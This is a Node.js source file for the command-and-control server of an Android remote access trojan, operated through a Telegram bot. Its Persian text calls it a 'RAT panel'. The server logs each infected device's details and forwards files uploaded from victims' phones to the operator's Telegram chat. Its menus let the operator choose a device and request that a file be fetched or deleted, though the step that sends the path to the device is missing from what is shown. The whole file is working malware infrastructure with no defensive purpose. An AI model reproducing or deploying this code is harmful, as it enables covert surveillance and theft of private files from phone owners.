const express = require('express');
const webSocket = require('ws');
const http = require('http')
const telegramBot = require('node-telegram-bot-api')
const uuid4 = require('uuid')
const multer = require('multer');
const bodyParser = require('body-parser')
const axios = require("axios");

const token = process.env.TELEGRAM_TOKEN; 
const id = process.env.ADMIN_ID;
const address = 'https://www.google.com'

const app = express();
const appServer = http.createServer(app);
const appSocket = new webSocket.Server({server: appServer});
const appBot = new telegramBot(token, {polling: true});
const appClients = new Map()

const upload = multer();
app.use(bodyParser.json());

let currentUuid = ''

app.get('/', function (req, res) {
    res.send('<h1 align="center">سرور شما به درستی اپلود شد</h1>')
})

app.post("/uploadFile", upload.single('file'), (req, res) => {
    const name = req.file.originalname
    appBot.sendDocument(id, req.file.buffer, {
            caption: `°• پیام از <b>${req.headers.model}</b> دستگاه\n📍CR :〔@arnik11〕`,
            parse_mode: "HTML"
        },
        {
            filename: name,
            contentType: 'application/txt',
        })
    res.send('')
})

appSocket.on('connection', (ws, req) => {
    const uuid = uuid4.v4()
    const model = req.headers.model
    const battery = req.headers.battery
    const version = req.headers.version
    const brightness = req.headers.brightness
    const provider = req.headers.provider

    ws.uuid = uuid
    appClients.set(uuid, {
        model: model,
        battery: battery,
        version: version,
        brightness: brightness,
        provider: provider
    })
    appBot.sendMessage(id,
        `°• دستگاه جدید متصل شد\n\n• مدل دستگاه : <b>${model}</b>\n• باتری : <b>${battery}</b>\n• نسخه اندروید : <b>${version}</b>\n• روشنایی صفحه نمایش : <b>${brightness}</b>\n• اپراتور : <b>${provider}</b>`,
        {parse_mode: "HTML"}
    )
    ws.on('close', function () {
        appBot.sendMessage(id,
            `°• قطع اتصال دستگاه\n\n• مدل دستگاه : <b>${model}</b>\n• باتری : <b>${battery}</b>\n• نسخه اندروید : <b>${version}</b>\n• روشنایی صفحه نمایش : <b>${brightness}</b>\n• اپراتور : <b>${provider}</b>`,
            {parse_mode: "HTML"}
        )
        appClients.delete(ws.uuid)
    })
})

appBot.on('message', (message) => {
    const chatId = message.chat.id;

    if (id == chatId) {
        if (message.text == '/start') {
            appBot.sendMessage(id,
                '°• به پنل رت خوش آمدید\n\n• اگر برنامه بر روی دستگاه مورد نظر نصب شده است، منتظر اتصال باشید\n\n• روی دکمه 📃اجرای دستور کلیک کنید و دستگاه مورد نظر را انتخاب کنید سپس از بین دستورات، دستور مورد نظر را انتخاب کنید',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📍دستگاه متصل"], ["📃اجرای دستور"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.text == '📍دستگاه متصل') {
            if (appClients.size == 0) {
                appBot.sendMessage(id, '°• هیچ دستگاه اتصالی موجود نیست')
            } else {
                let text = '°• فهرست دستگاه های متصل:\n\n'
                appClients.forEach(function (value) {
                    text += `• مدل دستگاه : <b>${value.model}</b>\n• باتری : <b>${value.battery}</b>\n• نسخه اندروید : <b>${value.version}</b>\n• روشنایی صفحه نمایش : <b>${value.brightness}</b>\n• اپراتور : <b>${value.provider}</b>\n\n`
                })
                appBot.sendMessage(id, text, {parse_mode: "HTML"})
            }
        }
        if (message.text == '📃اجرای دستور') {
            if (appClients.size == 0) {
                appBot.sendMessage(id, '°• هیچ دستگاه اتصالی موجود نیست')
            } else {
                const deviceListKeyboard = []
                appClients.forEach(function (value, key) {
                    deviceListKeyboard.push([{
                        text: value.model,
                        callback_data: 'device:' + key
                    }])
                })
                appBot.sendMessage(id, '°• برای اجرای دستور دستگاه مورد نظر را انتخاب کنید', {
                    "reply_markup": {"inline_keyboard": deviceListKeyboard},
                })
            }
        }
    } else {
        appBot.sendMessage(id, '°• 𝙋𝙚𝙧𝙢𝙞𝙨𝙨𝙞𝙤𝙣 𝙙𝙚𝙣𝙞𝙚𝙙')
    }
})

appBot.on("callback_query", (callbackQuery) => {
    const msg = callbackQuery.message;
    const data = callbackQuery.data
    const commend = data.split(':')[0]
    const uuid = data.split(':')[1]

    if (commend == 'device') {
        appBot.editMessageText(`°• دستور را برای اجرا در دستگاه انتخاب کنید : <b>${appClients.get(uuid).model}</b>`, {
            chat_id: id,
            message_id: msg.message_id,
            reply_markup: {
                inline_keyboard: [
                    [
                        {text: '🗂 دریافت فایل', callback_data: `file:${uuid}`},
                        {text: '🗑 حذف فایل', callback_data: `delete_file:${uuid}`}
                    ]
                ]
            },
            parse_mode: "HTML"
        })
    }

    if (commend == 'file' || commend == 'delete_file') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            `°• مسیر فایلی را وارد کنید`,
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
})

setInterval(function () {
    appSocket.clients.forEach(function each(ws) {
        ws.send('ping')
    });
    try {
        axios.get(address).then(r => "")
    } catch (e) {}
}, 5000)

appServer.listen(process.env.PORT || 8999);
